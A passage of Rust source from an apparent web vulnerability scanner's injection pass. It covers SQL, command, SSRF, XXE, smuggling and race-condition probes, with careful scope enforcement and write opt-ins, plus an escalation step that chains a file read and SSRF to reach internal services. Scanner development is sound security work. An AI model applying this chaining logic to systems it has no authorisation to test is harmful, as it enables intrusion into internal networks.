        let _ = tx.send(json!({
            "type": "log",
            "message": "POST requests are sent without the payloads that can make a DELETE or \
                        UPDATE reach more rows than the request names: an SQL OR, and anything \
                        that ends the statement early with a comment or a `;`. Errors, AND \
                        conditions and most delays are still tried, except on a parameter that \
                        looks like a list of ids, since inside an SQL IN (...) an AND selects \
                        another row. One that goes into such a list without looking like it is \
                        sent them. An injection only the payloads left out show (a query that \
                        matches nothing for the value sent, a delay on SQL Server) is untested \
                        there, not absent. `plessor inject --test-writes` sends them, and so \
                        does test_injection of crossfyre mcp with test_writes, against a target \
                        you are willing to change."
        }));
    }
    // On its own, and only where the check would have run: it needs a JSON body.
    if (classes.is_empty() || classes.iter().any(|c| c == "nosql"))
        && params.endpoints.iter().any(|ep| {
            narrowed(ep) && ep.body_type.eq_ignore_ascii_case("json") && !ep.body.is_empty()
        })
    {
        let _ = tx.send(json!({
            "type": "log",
            "message": format!(
                "NoSQL injection is not tested in the JSON body of a POST, so it may still be \
                 there: its operator matches every record, so a delete would reach them all. \
                 {WITH_WRITES}"
            )
        }));
    }
    let mut tasks = params.tasks.clamp(1, 16);

    let mut found = 0i64;
    let mut done = 0i64;
    let mut spawned: usize = 0;
    let mut set: tokio::task::JoinSet<(InjEndpoint, EndpointOutcome)> = tokio::task::JoinSet::new();
    // Endpoints the target stopped answering while the pass was at full width.
    // Retried one at a time afterwards rather than written off: the failure is
    // a statement about how hard we were pushing, not about the endpoint.
    let mut starved: Vec<InjEndpoint> = Vec::new();
    let mut retrying = false;
    /// Endpoints that answered nothing at all, from the start of the pass,
    /// before the target is called down rather than busy.
    ///
    /// The signal is "not one baseline has succeeded anywhere", which is why it
    /// can be this blunt. A target that is merely overloaded answers something
    /// eventually, and the first endpoint that does disarms this for the rest
    /// of the pass. A target that is down answers nothing, and every endpoint
    /// after that costs four sites times three baseline attempts times the full
    /// timeout, with the pacer serialising on top.
    ///
    /// Four. A full width of workers is eight, but with the baseline retries
    /// skipped on a host that has never answered, four endpoints is already
    /// dozens of requests and every one of them came back with nothing.
    const DEAD_HOST_STREAK: u32 = 4;
    let mut dead_streak: u32 = 0;
    let mut ever_answered = false;
    let mut queue = params
        .endpoints
        .iter()
        .take(MAX_ENDPOINTS)
        .cloned()
        .collect::<std::collections::VecDeque<_>>();

    loop {
        while set.len() < tasks {
            let Some(ep) = queue.pop_front() else { break };
            if !in_scope(&params.target, &ep.url, &authorised_arc) {
                let _ = tx.send(json!({
                    "type": "log",
                    "message": format!(
                        "skipping {} - not on the scan target's host ({}). Active payloads are \
                         never sent off-scope.",
                        ep.url, params.target
                    )
                }));
                done += 1;
                continue;
            }
            // Round-robin the sessions so consecutive workers land on
            // different ones.
            let worker_client = if session_clients.is_empty() {
                client.clone()
            } else {
                let n = session_clients.len() + 1;
                match spawned % n {
                    0 => client.clone(),
                    k => session_clients[k - 1].clone(),
                }
            };
            spawned += 1;
            let ctx = EndpointCtx {
                test_writes: params.test_writes,
                client: worker_client,
                client_nr: client_nr.clone(),
                oast: oast.clone(),
                oob_reg: listening.as_ref().map(|l| l.reg.clone()),
                oob_queue: Arc::clone(&oob_queue),
                varying: Arc::clone(&varying),
                classes: Arc::clone(&classes),
                unauthenticated: params.auth.is_none(),
                inv_seen: Arc::clone(&inv_seen),
                rl_seen: Arc::clone(&rl_seen),
                cors_seen: Arc::clone(&cors_seen),
                found_seen: Arc::clone(&found_seen),
                chain_targets: Arc::clone(&chain_targets),
                learned: Arc::clone(&learned),
                ssrf_sites: Arc::clone(&ssrf_sites),
                race: race.clone(),
                race_budget: Arc::clone(&race_budget),
                raw: Arc::clone(&raw),
                skips: Arc::clone(&skips),
                answered: Arc::clone(&answered),
                xml_seen: Arc::clone(&xml_seen),
                tx: tx.clone(),
            };
            set.spawn(async move {
                let ep2 = ep.clone();
                (ep2, run_endpoint(ep, ctx).await)
            });
        }
        match set.join_next().await {
            Some(Ok((ep, outcome))) => {
                found += outcome.found;
                done += 1;
                if outcome.starved && !retrying {
                    starved.push(ep);
                }
                // A target that has answered nothing at all is down, not
                // busy, and every endpoint after that is a full timeout per
                // baseline attempt for an oracle that cannot run.
                //
                // Measured against juice-shop, which wedges under an injection
                // pass and then answers nothing: 445 endpoints, every one
                // starving, the engine at 0% CPU with every request waiting out
                // its timeout. From the caller's side that is a hang.
                //
                // The first version of this only looked while `retrying`, on
                // the reasoning that the single-file retry is where a fair
                // chance has already been given. It never fired, because the
                // pacer serialises after four consecutive failures and the
                // wide first phase was already one request at a time: against
                // 40 endpoints on a silent target the pass had not reached the
                // retry after ten minutes. The signal has to be phase
                // agnostic, so it is this: not one baseline has succeeded
                // anywhere yet.
                if !outcome.starved {
                    ever_answered = true;
                }
                if !ever_answered {
                    dead_streak += 1;
                    if dead_streak >= DEAD_HOST_STREAK {
                        let left = queue.len() + set.len();
                        let _ = tx.send(json!({
                            "type": "log",
                            "message": format!(
                                "the target is not answering: {DEAD_HOST_STREAK} endpoints in \
                                 and not one baseline request has succeeded, so no oracle has \
                                 been able to run. Abandoning this pass with {left} endpoint(s) \
                                 untested rather than spending a timeout on each. They were not \
                                 examined, so they are not evidence about the target. Check that \
                                 the host is up and reachable from this node and run it again."
                            ),
                            "endpoints_untested": left,
                            "reason": "target not answering",
                        }));
                        queue.clear();
                        set.abort_all();
                        break;
                    }
                }
            }
            Some(Err(_)) => done += 1,
            None => {
                if !starved.is_empty() && !retrying {
                    // Second pass, single file, so a target that could not keep
                    // up with eight workers gets a fair chance.
                    retrying = true;
                    tasks = 1;
                    let _ = tx.send(json!({
                        "type": "log",
                        "message": format!(
                            "{} endpoint(s) stopped answering under load; retrying them one at a \
                             time",
                            starved.len()
                        )
                    }));
                    queue.extend(starved.drain(..));
                    continue;
                }
                break;
            }
        }
        if done % 3 == 0 || done == total {
            let _ = tx.send(json!({"type":"progress","processed":done,"total":total}));
        }
        // Report the cost as the pass goes, not only when it ends.
        //
        // Both Mutillidae measurements ran past their harness deadline, so the
        // end-of-pass report never arrived and two runs produced no cost data at
        // all - which is the one thing the meter exists to prevent. A number
        // that only appears when everything went well is not a diagnostic.
        if done > 0 && done % METER_EVERY == 0 {
            report_cost(&tx, done, total);
        }
    }

    // Out-of-band callbacks. Everything that was going to call back has had the whole pass
    // to do it, so the wait here is once for all of them, not per payload.
    if let Some(listening) = listening {
        let pending: Vec<PendingOob> = oob_queue
            .lock()
            .map(|mut v| std::mem::take(&mut *v))
            .unwrap_or_default();
        if !pending.is_empty() {
            let _ = tx.send(json!({
                "type": "log",
                "message": format!(
                    "{} out-of-band payload(s) sent; reading the last of their callbacks",
                    pending.len()
                )
            }));
        }
        let heard = listening.collect(&pending, &tx).await;
        found += report_proven(pending, &heard.callbacks, &found_seen, &tx);
    }

    // The escalation pass. A file read that discloses a configuration file also
    // discloses the addresses in it, and a confirmed SSRF is a way to reach
    // them. Both halves come from probes this pass ran, but they can run in
    // either order, so the crossing happens HERE rather than wherever the two
    // happened to meet. Order deciding whether a chain is found is not a
    // property a scanner should have.
    found += escalate_learned(
        &client,
        client_nr.as_ref(),
        &learned,
        &ssrf_sites,
        &authorised_arc,
        &found_seen,
        &tx,
    )
    .await;

    // What this pass cost, in the operator's terms. A scan that takes an hour
    // is a defect; a scan that took an hour because it sent 41,000 requests is
    // a capacity decision. Only one of those can be acted on, and until this
    // was reported the difference was a guess.
    report_cost(&tx, done, total);
    {
        let total_skips = skips.load(Ordering::Relaxed);
        if total_skips > SKIPS_SPELLED_OUT {
            let _ = tx.send(json!({
                "type": "log",
                "message": format!(
                    "{total_skips} injection sites were skipped because the endpoint did not \
                     answer a baseline request; the first {SKIPS_SPELLED_OUT} are named above. \
                     Those sites were not tested, which is not the same as their coming back \
                     clean. A count this high usually means the pass was pushing harder than the \
                     target could answer rather than that the endpoints are broken."
                )
            }));
        }
    }

    let _ = tx.send(json!({"type":"done","found":found}));
}

/// Point a confirmed SSRF at the addresses a disclosed config file named.
///
/// Nothing here reads a finding list: the input is addresses learned from a file
/// this pass actually read, and each one is re-tested through the bug before it
/// is named, with the same two controls the estate-wide chain uses.
#[allow(clippy::too_many_arguments)]
async fn escalate_learned(
    client: &Client,
    client_nr: Option<&Client>,
    learned: &std::sync::Mutex<Vec<crate::chain::InternalTarget>>,
    ssrf_sites: &std::sync::Mutex<Vec<Site>>,
    authorised: &crate::scope::Scope,
    found_seen: &SeenSet,
    tx: &mpsc::UnboundedSender<Value>,
) -> i64 {
    let targets: Vec<crate::chain::InternalTarget> = match learned.lock() {
        Ok(l) => l.clone(),
        Err(_) => return 0,
    };
    let sites: Vec<Site> = match ssrf_sites.lock() {
        Ok(s) => s.clone(),
        Err(_) => return 0,
    };
    if std::env::var("PLESSOR_TRACE_CHAIN").is_ok() {
        eprintln!(
            "plessor escalation: {} learned address(es), {} confirmed fetch site(s)",
            targets.len(),
            sites.len()
        );
    }
    if targets.is_empty() || sites.is_empty() {
        // Say it only when there was something to cross. A pass with no file
        // read and no SSRF has nothing to report here.
        if !targets.is_empty() {
            let _ = tx.send(json!({
                "type": "log",
                "message": format!(
                    "a configuration file named {} internal address(es), but no server-side fetch \
                     was confirmed on this target, so whether the application can reach them was \
                     NOT established. They are recorded on the file-read finding.",
                    targets.len()
                )
            }));
        }
        return 0;
    }

    let authorised_targets: Vec<&crate::chain::InternalTarget> = targets
        .iter()
        .filter(|t| authorised.admits(&t.host, Some(t.port)))
        .collect();
    let refused = targets.len() - authorised_targets.len();
    if refused > 0 {
        let _ = tx.send(json!({
            "type": "log",
            "message": format!(
                "{refused} address(es) named by a disclosed configuration file are not in the \
                 authorised scope, so the confirmed fetch was not pointed at them. A leaked \
                 address is not an authorised one."
            )
        }));
    }
    if authorised_targets.is_empty() {
        return 0;
    }

    let _ = tx.send(json!({
        "type": "log",
        "message": format!(
            "escalation pass: a disclosed configuration named {} authorised address(es), and {} \
             confirmed server-side fetch(es) can be pointed at them.",
            authorised_targets.len(),
            sites.len()
        )
    }));
    for site in sites.iter().take(2) {
        let _ = tx.send(json!({
            "type": "log",
            "message": format!(
                "escalation pass: pointing `{}` on {} at {}",
                site.param,
                site.url,
                authorised_targets
                    .iter()
                    .map(|t| t.url())
                    .collect::<Vec<_>>()
                    .join(", ")
            )
        }));
    }
    let sender = client_nr.unwrap_or(client);
    let mut found = 0i64;
    let mut tested = 0usize;
    // Kept apart from `found`: a chain that was reached but already reported is
    // a completely different thing from one that was never reachable, and the
    // first version said "nothing answered" for both.
    let mut reached_any = 0usize;
    for site in sites.iter().take(2) {
        // Control A: what this application says when a fetch cannot connect.
        let Some(ctrl) = fetch_through(sender, site, crate::ssrf::CLOSED_INTERNAL).await else {
            continue;
        };
        let mut control_b: std::collections::HashMap<String, String> =
            std::collections::HashMap::new();
        let mut reached: Vec<Value> = Vec::new();
        for t in authorised_targets.iter().take(crate::chain::MAX_TARGETS) {
            let cb = match control_b.get(&t.host) {
                Some(b) => b.clone(),
                None => {
                    let Some(r) = fetch_through(sender, site, &t.control_url()).await else {
                        continue;
                    };
                    control_b.insert(t.host.clone(), r.body.clone());
                    r.body
                }
            };
            let Some(hit) = fetch_through(sender, site, &t.url()).await else {
                continue;
            };
            tested += 1;
            if std::env::var("PLESSOR_TRACE_CHAIN").is_ok() {
                let cut = |b: &str| b.chars().take(90).collect::<String>();
                eprintln!(
                    "plessor chain {}:\n  hit  = {}\n  ctrlA= {}\n  ctrlB= {}",
                    t.url(),
                    cut(&hit.body),
                    cut(&ctrl.body),
                    cut(&cb)
                );
            }
            if !crate::chain::answered(&hit.body, &ctrl.body, &cb) {
                continue;
            }
            reached.push(crate::chain::reached_note(t, None));
        }
        if reached.is_empty() {
            continue;
        }
        reached_any += reached.len();
        let named: Vec<String> = reached
            .iter()
            .map(|v| {
                format!(
                    "{}:{}",
                    v.get("host").and_then(|x| x.as_str()).unwrap_or("?"),
                    v.get("port").and_then(|x| x.as_u64()).unwrap_or(0)
                )
            })
            .collect();
        let f = Finding::new(
            "plessor-chain",
            // Its own class rather than `ssrf`, and not for tidiness: findings
            // are deduplicated on class, path, parameter and location, so
            // reusing `ssrf` here means this is silently dropped as a repeat of
            // the SSRF finding that produced it. It is also a different claim -
            // two bugs composing - and deserves to be searchable as one.
            "chain",
            "A disclosed config file's internal services are reachable through this application",
            "critical",
            &site.url,
        )
        .method(&site.method)
        .param(&site.param)
        .location(site.where_token())
        .describe(format!(
            "Two bugs on this target compose into one path, and both halves were demonstrated \
             rather than inferred. A file read on this application disclosed its own \
             configuration, which named these internal addresses; this parameter makes the server \
             fetch a URL and hand back the answer; and pointing it at those addresses reached {}. \
             Each was confirmed the same way the estate-wide check does it: asked for, then asked \
             for a closed port on the SAME host, so the difference is the service answering rather \
             than the network. An attacker does not need to guess an internal address here, \
             because the application told them, and does not need a route in, because the \
             application is the route. The config file's credentials are for those exact services, \
             so treat them as disclosed and rotate before fixing either parameter.",
            named.join(", ")
        ))
        .with("reached_internal_services", json!(reached))
        .with("chained", json!(true))
        .build();
        if seen_once(found_seen, finding_identity(&f)) {
            let _ = tx.send(json!({"type":"finding","data": f}));
            found += 1;
        }
    }
    if found == 0 && reached_any == 0 {
        let _ = tx.send(json!({
            "type": "log",
            "message": format!(
                "escalation pass: {tested} address(es) were tried through the confirmed fetch and \
                 none answered differently from a closed port on the same host, so the \
                 application cannot reach what its own configuration names. The disclosure stands \
                 on its own."
            )
        }));
    }
    found
}

/// How often the pass reports what it has spent so far.
const METER_EVERY: i64 = 5;

/// Emit the cost meter: totals, then the most expensive classes.
///
/// Engine-seconds, not wall-clock: workers run concurrently, so the column sums
/// past the pass duration. The ratios are the point, and they are what said the
/// file-inclusion oracle was half of everything while the command-injection one
/// everybody suspected was two percent.
fn report_cost(tx: &mpsc::UnboundedSender<Value>, done: i64, total: i64) {
    let (reqs, wait_ms, pace_ms, fails) = crate::probe::meter::snapshot();
    if reqs == 0 {
        return;
    }
    let _ = tx.send(json!({
        "type": "log",
        "message": format!(
            "injection pass ({done}/{total} endpoints): {reqs} requests, {}s waiting on the \
             target, {}s pacing back-off, {fails} that never answered",
            wait_ms / 1000,
            pace_ms / 1000
        )
    }));
    let by_class = crate::probe::meter::by_class();
    let line = by_class
        .iter()
        .filter(|(_, ms, _)| *ms >= 1000)
        .take(8)
        .map(|(c, ms, n)| format!("{c} {}s/{n}", ms / 1000))
        .collect::<Vec<_>>()
        .join(", ");
    if !line.is_empty() {
        let _ = tx.send(json!({
            "type": "log",
            "message": format!("injection pass, engine-seconds by class: {line}")
        }));
    }
}

/// Hosts an injection pass is allowed to touch.
///
/// A crawl of Mutillidae picked up a donate form whose action is
/// `https://www.paypal.com/cgi-bin/webscr`, that endpoint reached this engine,
/// and it sent SQL injection payloads to PayPal. Nothing downstream of the
/// crawler was checking, so a single off-site form action was enough to point
/// active probes at a third party's production service.
///
/// The scan target defines the scope. An endpoint on another host is skipped and
/// said out loud. When no target is given the caller is trusted, because that is
/// an explicit endpoint list from an operator rather than something a crawl
/// produced.
///
/// `extra` widens it, and only an operator can put anything in there. See
/// `scope`: nothing a scan discovers is ever added, because "the scanner found
/// this" and "you may attack this" are different sentences.
/// Drop every endpoint whose host is outside the scan's scope, saying so for each.
///
/// The injection pass checks endpoint by endpoint as it goes. Structure fuzzing,
/// request-shape discovery and authorization testing take the same kind of list
/// and filter it here before anything is sent, so all four keep to one fence:
/// the target's host, and what the operator put on the workspace scope list.
pub(crate) fn keep_in_scope<T>(
    target: &str,
    scope: &[String],
    endpoints: Vec<T>,
    url_of: impl Fn(&T) -> &str,
    tx: &mpsc::UnboundedSender<Value>,
) -> Vec<T> {
    let (authorised, _refused) = crate::scope::parse(scope);
    endpoints
        .into_iter()
        .filter(|ep| {
            let url = url_of(ep);
            let ok = in_scope(target, url, &authorised);
            if !ok {
                let _ = tx.send(json!({"type": "log", "message": format!(
                    "skipping {url}: its host is neither the scan target ({target}) nor on the \
                     workspace scope list, so nothing is sent at it."
                )}));
            }
            ok
        })
        .collect()
}

pub(crate) fn in_scope(target: &str, url: &str, extra: &crate::scope::Scope) -> bool {
    if host_of(target).is_empty() {
        return true;
    }
    // The host is read the way the clients that send to it read it, with the url
    // crate. Read as text up to the first '/', `https://a.test:x@b.test/` names
    // a.test and `https://a.test:443?@b.test/` names b.test, and the request goes
    // to the other one in both.
    let Ok(parsed) = reqwest::Url::parse(url) else {
        // A reference with no host of its own is resolved against the target.
        return host_of(url).is_empty();
    };
    let Some(host) = parsed.host_str() else {
        return false;
    };
    // A port difference on the same name is the same service to an operator who
    // named the host; a different name is not.
    if target_host(target).is_some_and(|t| t.eq_ignore_ascii_case(host)) {
        return true;
    }
    extra.admits(host, port_of(url))
}

/// The scan target's host as the url crate reads it. A target written without a
/// scheme is read as an http URL, which gives the same host.
fn target_host(target: &str) -> Option<String> {
    let parsed = reqwest::Url::parse(target)
        .ok()
        .filter(|u| u.has_host())
        .or_else(|| reqwest::Url::parse(&format!("http://{target}")).ok())?;
    parsed.host_str().map(str::to_string)
}

/// The URL's port: what it says, or what its scheme implies.
///
/// A rule written `redis.internal:6379` has to match a URL that says `:6379`,
/// and a rule written `api.example.com:443` has to match `https://api.example.com/`
/// which does not say a port at all.
fn port_of(url: &str) -> Option<u16> {
    reqwest::Url::parse(url).ok()?.port_or_known_default()
}

/// Everything one endpoint worker needs. Cloned per endpoint; the clients are
/// connection-pool handles and the sets are shared behind a mutex, so this is
/// cheap.
struct EndpointCtx {
    client: Client,
    client_nr: Option<Client>,
    oast: Option<Arc<crate::oast::OastClient>>,
    /// One correlation for the whole pass. Every out-of-band payload rides it,
    /// tagged with its own marker, which matches a callback read while the pass runs to
    /// the finding waiting on it.
    oob_reg: Option<Arc<crate::oast::OastReg>>,
    oob_queue: Arc<OobQueue>,
    varying: Arc<VaryingPaths>,
    classes: Arc<Vec<String>>,
    /// Whether this scan is running without credentials. The public-exposure
    /// oracle's whole claim is "an anonymous caller gets this", so it must not
    /// run when the request carries a session.
    unauthenticated: bool,
    /// Opt-in to injecting into a method that overwrites or destroys.
    test_writes: bool,
    inv_seen: Arc<SeenSet>,
    rl_seen: Arc<SeenSet>,
    cors_seen: Arc<SeenSet>,
    found_seen: Arc<SeenSet>,
    xml_seen: Arc<SeenSet>,
    /// Addresses other engines observed on this estate, for a confirmed SSRF to
    /// be tested against. See `chain`.
    chain_targets: Arc<Vec<crate::chain::InternalTarget>>,
    /// Addresses THIS pass learned, from configuration files a file-read
    /// disclosed. Filled during the pass and drained afterwards, so the order
    /// probes happened to run in cannot decide whether a chain is found.
    learned: Arc<std::sync::Mutex<Vec<crate::chain::InternalTarget>>>,
    /// Sites where a reflected SSRF was confirmed, kept so the escalation pass
    /// has somewhere to point the addresses it learned later.
    ssrf_sites: Arc<std::sync::Mutex<Vec<Site>>>,
    /// Present only when the caller named the `race` class. Carries what the
    /// race probe needs to build its own connections, because the shared client
    /// is paced against the host and pacing is the opposite of what this check
    /// requires.
    race: Option<Arc<crate::race::Recipe>>,
    /// How many endpoints are still allowed a race burst this scan. Shared, and
    /// small: every burst is eight real state changes on somebody's
    /// application.
    race_budget: Arc<AtomicUsize>,
    /// How the opt-in smuggling probe's raw sockets leave this machine: the pass's
    /// egress and private-address rule.
    raw: Arc<crate::rawhttp::Route>,
    /// How many sites have been skipped for a missing baseline, and how many of
    /// those were spelled out.
    ///
    /// The last Mutillidae pass emitted 86 of these, one per site, and the node
    /// keeps the newest fifty operator notes. So the messages that actually
    /// change what a reader believes - "out-of-band callbacks are UNAVAILABLE",
    /// "time-based oracles are OFF for this host" - were pushed out of the ring
    /// by the same sentence repeated eighty-six times. Loud and repetitive is
    /// its own kind of silent.
    skips: Arc<AtomicUsize>,
    /// Set the first time any baseline request anywhere on this host comes
    /// back. Until it is set, the retries below are skipped: a target that has
    /// never answered is not a target that is busy.
    answered: Arc<std::sync::atomic::AtomicBool>,
    tx: mpsc::UnboundedSender<Value>,
}

/// How many skipped sites are named individually before they are counted.
const SKIPS_SPELLED_OUT: usize = 5;

/// Sites to try on one endpoint before giving up on it, while nothing on the
/// host has answered anything yet. Four, because four sites that each went
/// unanswered through the full timeout is already the answer, and the cap on
/// sites per endpoint is sixteen.
const SITES_BEFORE_GIVING_UP: usize = 4;

/// What one endpoint's pass produced.
struct EndpointOutcome {
    found: i64,
    /// Every site was skipped because the target stopped answering. That is a
    /// statement about load, not about the endpoint, so the driver retries it.
    starved: bool,
}

/// Probe one endpoint end to end.
async fn run_endpoint(mut ep: InjEndpoint, ctx: EndpointCtx) -> EndpointOutcome {
    let EndpointCtx {
        test_writes,
        client,
        client_nr,
        oast,
        oob_reg,
        oob_queue,
        varying,
        classes,
        unauthenticated,
        inv_seen,
        rl_seen,
        cors_seen,
        found_seen,
        xml_seen,
        chain_targets,
        learned,
        ssrf_sites,
        race,
        race_budget,
        raw,
        skips,
        answered,
        tx,
    } = ctx;
    let want = |c: &str| classes.is_empty() || classes.iter().any(|x| x == c);
    let oast = oast.as_deref();
    let mut found = 0i64;
    // Before anything is sent. The first version of this check sat further down,
    // after the inventory, rate-limit, CORS and XXE probes had already run, so
    // the endpoint was hit 118 times and the record was still gone. A gate that
    // is not the first thing in the function is not a gate.
    if destroys_a_resource(&ep.method) && !test_writes {
        let _ = tx.send(json!({"type":"log","message": format!(
            "skipped {} {} without sending anything at it: the method itself overwrites or \
             destroys the resource, so the request IS the damage and there is no version of it \
             that is only a test. Whether it is injectable is untested here, not clean. \
             {WITH_WRITES}",
            ep.method, ep.url
        )}));
        return EndpointOutcome {
            found: 0,
            starved: false,
        };
    }
    let path_is_tested = |ep: &InjEndpoint| {
        let sites = sites_for(ep, &varying);
        sites.iter().any(|site| site.loc == Loc::Path)
    };
    if !keep_to_a_test(&mut ep, test_writes, path_is_tested, &tx) {
        return EndpointOutcome {
            found: 0,
            starved: false,
        };
    }
    let mut sites = 0usize;
    let mut starved = 0usize;
    // What this endpoint looked like before anything was sent at it, so the pass
    // can tell afterwards whether it did something to the target. The SITE is
    // carried with the shape, not just the numbers: the first site to answer is
    // not always the first site tried, and comparing one site's "before" against
    // another site's "after" would report a target that moved when nothing did.
    let mut first_baseline: Option<(Site, u16, usize)> = None;
    if want("inventory") {
        for f in crate::probe::spent("inventory", probe_inventory(&client, &ep, &inv_seen)).await {
            let _ = tx.send(json!({"type":"finding","data":f}));
            found += 1;
        }
    }
    if want("ratelimit") {
        if let Some(f) =
            crate::probe::spent("ratelimit", probe_ratelimit(&client, &ep, &rl_seen, &tx)).await
        {
            let _ = tx.send(json!({"type":"finding","data":f}));
            found += 1;
        }
    }
    if want("cors") {
        if let Some(f) = crate::probe::spent("cors", probe_cors(&client, &ep, &cors_seen)).await {
            let _ = tx.send(json!({"type":"finding","data":f}));
            found += 1;
        }
    }
    // Request smuggling, named explicitly only. Confirming a desync leaves a
    // partial request on a connection that may be shared, so it is never part
    // of a default sweep - the same rule as prototype pollution, for the same
    // reason: this one cannot leave the target as it found it.
    if classes.iter().any(|c| c == "smuggling")
        && crate::inject::seen_once(&xml_seen, format!("smuggle:{}", host_of(&ep.url)))
    {
        if let Some(f) =
            crate::probe::spent("smuggling", crate::smuggle::probe(&ep.url, &raw)).await
        {
            let _ = tx.send(json!({"type":"finding","data":f}));
            found += 1;
        }
    }
    // Race conditions, named explicitly only, and rationed. Same rule again:
    // proving a single-use limit can be used twice means using it twice, so the
    // budget is spent on the first few endpoints that could carry one rather
    // than on all of them.
    if let Some(recipe) = race.as_ref().filter(|_| crate::race::eligible(&ep)) {
        let took = race_budget
            .fetch_update(Ordering::Relaxed, Ordering::Relaxed, |n| {
                (n > 0).then(|| n - 1)
            })
            .is_ok();
        if took {
            let out = crate::probe::spent("race", crate::race::probe(recipe, &ep)).await;
            if let Some(msg) = out.note {
                let _ = tx.send(json!({"type": "log", "message": format!("   inject: {msg}")}));
            }
            if let Some(f) = out.finding {
                let _ = tx.send(json!({"type":"finding","data":f}));
                found += 1;
            }
        }
    }
    if want("xxe") {
        for f in crate::probe::spent(
            "xxe",
            crate::xml::probe(
                &client,
                &ep.method,
                &ep.url,
                oast,
                oob_reg.as_deref(),
                Some(&oob_queue),
                &xml_seen,
            ),
        )
        .await
        {
            let _ = tx.send(json!({"type":"finding","data":f}));
            found += 1;
        }
    }
    // Personal data served to a caller who never authenticated. Only meaningful
    // when the scan itself holds no credentials, which is what
    // `unauthenticated` records.
    if want("exposure") && unauthenticated {
        let alts: Vec<(usize, Vec<String>)> = varying
            .get(&format!("{}{}", host_of(&ep.url), path_only(&ep.url)))
            .map(|m| m.iter().map(|(i, v)| (*i, v.clone())).collect())
            .unwrap_or_default();
        let declared = declared_path_indices(&ep);
        if let Some(f) = crate::probe::spent(
            "exposure",
            crate::exposure::probe(&client, &ep.method, &ep.url, &alts, &declared),
        )
        .await
        {
            let _ = tx.send(json!({"type":"finding","data":f}));
            found += 1;
        }
    }
    for site in sites_for(&ep, &varying) {
        // Of the site and not of the endpoint, whose body may go out with another method.
        let more_rows = may_reach_more_rows(&site.method, test_writes);
        // Every oracle on this site compares against the baseline, so losing it
        // loses the site - silently, which is the problem. One timed-out
        // request was enough to drop a whole endpoint, and on a target being
        // hit by time-based probes on other workers that happens: PHP's worker
        // pool is finite and a few five-second sleeps exhaust it.
        //
        // Retry before giving up, and when it still fails, say which endpoint
        // was skipped instead of leaving a hole that reads as "nothing here".
        let mut baseline = None;
        // Three attempts while the host is known to be alive, one while it has
        // never answered anything. The retries are for a live target whose
        // worker pool is momentarily exhausted, which is a real case and the
        // reason they exist. They are waste on a target that is down, and the
        // waste is what turns a pass into hours: every site pays three
        // timeouts, three escalating sleeps and the pacer's delay on top, so
        // one endpoint with sixteen sites costs minutes and an endpoint list
        // costs an afternoon. Measured against a peer that accepts and never
        // answers: one endpoint, one worker, a one-second timeout, and the pass
        // had not produced a single outcome after 280 seconds.
        let attempts = if answered.load(Ordering::Relaxed) {
            3
        } else {
            1
        };
        for attempt in 0..attempts {
            if attempt > 0 {
                tokio::time::sleep(Duration::from_millis(500 * attempt)).await;
            }
            if let Some(r) =
                crate::probe::spent("baseline", send_site(&client, &site, &site.base_value)).await
            {
                answered.store(true, Ordering::Relaxed);
                // The site's own value, no payload: this is what "normal" costs
                // here, and it is what the time-based oracles measure against.
                crate::probe::observe_latency(&site.url, r.elapsed_ms);
                baseline = Some(r);
                break;
            }
        }
        sites += 1;
        if first_baseline.is_none() {
            if let Some(b) = &baseline {
                first_baseline = Some((site.clone(), b.status, b.body.len()));
            }
        }
        let Some(baseline) = baseline else {
            starved += 1;
            // Stop walking this endpoint's sites once it is clear the host is
            // not answering any of them. Sixteen sites each paying a full
            // timeout is most of what a doomed endpoint costs, and the
            // remaining twelve cannot say anything the first four did not.
            // Only while nothing on the host has ever answered: on a live
            // target a site that does not answer is about that site.
            if !answered.load(Ordering::Relaxed) && starved >= SITES_BEFORE_GIVING_UP {
                let _ = tx.send(json!({"type":"log","message": format!(
                    "stopped testing {} {} after {starved} sites: the host has not answered a \
                     single baseline request, so the rest of its sites would each cost a \
                     timeout to learn the same thing.",
                    ep.method, ep.url
                )}));
                break;
            }
            let n = skips.fetch_add(1, Ordering::Relaxed);
            if n < SKIPS_SPELLED_OUT {
                let _ = tx.send(json!({
                    "type": "log",
                    "message": format!(
                        "skipped {} {} ({}): the endpoint did not answer a baseline request after \
                         3 attempts, so no oracle could run against it",
                        site.method, site.url, site.where_label()
                    )
                }));
            }
            continue;
        };
        // One injection point can be more than one kind of sink: PHP's
        // include() takes a local path AND a URL, so the same parameter is both
        // LFI and SSRF, with different severities and different fixes. Every
        // class runs.
        //
        // A cap of four confirmed classes per point used to sit here, meant to
        // stop an endpoint that executes everything from burning requests. It
        // was a guess, and it reintroduced the exact bug it was written beside:
        // Mutillidae's `?page=` confirms SQLi, XSS, command injection and SSRF
        // before the LFI probe is reached, so the file read - the most severe of
        // the five - was cut off by the cap and looked like a detection failure.
        // Cost is already bounded by the concurrency limit and by each probe's
        // own request budget. Hiding findings is not an acceptable way to buy
        // time.
        // A target whose ordinary pages already take as long as the sleep we
        // would inject cannot be measured this way, and the time-based oracles
        // return nothing there. Nothing is not the same as "clean", so say it
        // once per host - a scanner that quietly stops testing a class produces
        // a report indistinguishable from one that tested it and found nothing.
        if let crate::probe::Timing::Hopeless { slow_normal_ms } =
            crate::probe::timing(&site.url, SLEEP_SECS, SLEEP_THRESHOLD_MS)
        {
            if seen_once(&xml_seen, format!("slowhost:{}", host_of(&site.url))) {
                let _ = tx.send(json!({
                    "type": "log",
                    "message": format!(
                        "time-based SQL and command-injection oracles are OFF for {}: its own \
                         unpayloaded responses run to {}ms, at or past the {}s sleep they inject, \
                         so a delay here could not be told from the application being busy. Their \
                         absence from the results is not evidence. Reflected, error-based and \
                         out-of-band detection for both classes is unaffected.",
                        host_of(&site.url),
                        slow_normal_ms,
                        SLEEP_SECS
                    )
                }));
            }
        }
        let mut hits = 0usize;
        let emit = |f: Value, hits: &mut usize| {
            if !seen_once(&found_seen, finding_identity(&f)) {
                return;
            }
            let _ = tx.send(json!({"type":"finding","data":f}));
            *hits += 1;
        };
        if want("sqli") {
            if let Some(f) =
                crate::probe::spent("sqli", probe_sqli(&client, &site, &baseline, more_rows)).await
            {
                emit(f, &mut hits);
            }
        }
        if want("cmdi") {
            if let Some(f) = crate::probe::spent(
                "cmdi",
                probe_cmdi(
                    &client,
                    &site,
                    more_rows,
                    oast,
                    oob_reg.as_deref(),
                    Some(&oob_queue),
                ),
            )
            .await
            {
                emit(f, &mut hits);
            }
        }
        if want("ssrf") {
            if let Some(f) = crate::probe::spent(
                "ssrf",
                probe_ssrf(
                    &client,
                    client_nr.as_ref(),
                    &site,
                    oast,
                    oob_reg.as_deref(),
                    Some(&oob_queue),
                    &chain_targets,
